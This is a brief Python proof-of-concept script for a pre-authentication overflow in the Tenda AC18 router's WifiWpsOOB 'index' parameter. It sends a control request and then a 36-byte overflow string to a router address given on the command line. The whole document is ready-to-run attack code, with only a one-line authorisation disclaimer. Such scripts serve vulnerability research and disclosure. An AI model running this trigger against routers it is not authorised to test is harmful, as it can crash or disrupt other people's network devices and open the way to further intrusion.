#!/usr/bin/env python3
"""Tenda AC18 V15.03.05.19(6318) - pre-auth overflow via WifiWpsOOB index.

Only use against a device you own or are authorized to test.
"""
import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"


def get(value):
    q = urllib.parse.urlencode({"index": value})
    try:
        with urllib.request.urlopen(f"{BASE}/goform/WifiWpsOOB/x.jpg?{q}", timeout=10) as r:
            print(r.status, r.read(80))
    except Exception as e:
        print("exception:", type(e).__name__)


if __name__ == "__main__":
    get("1")            # control
    get("A" * 36)       # trigger
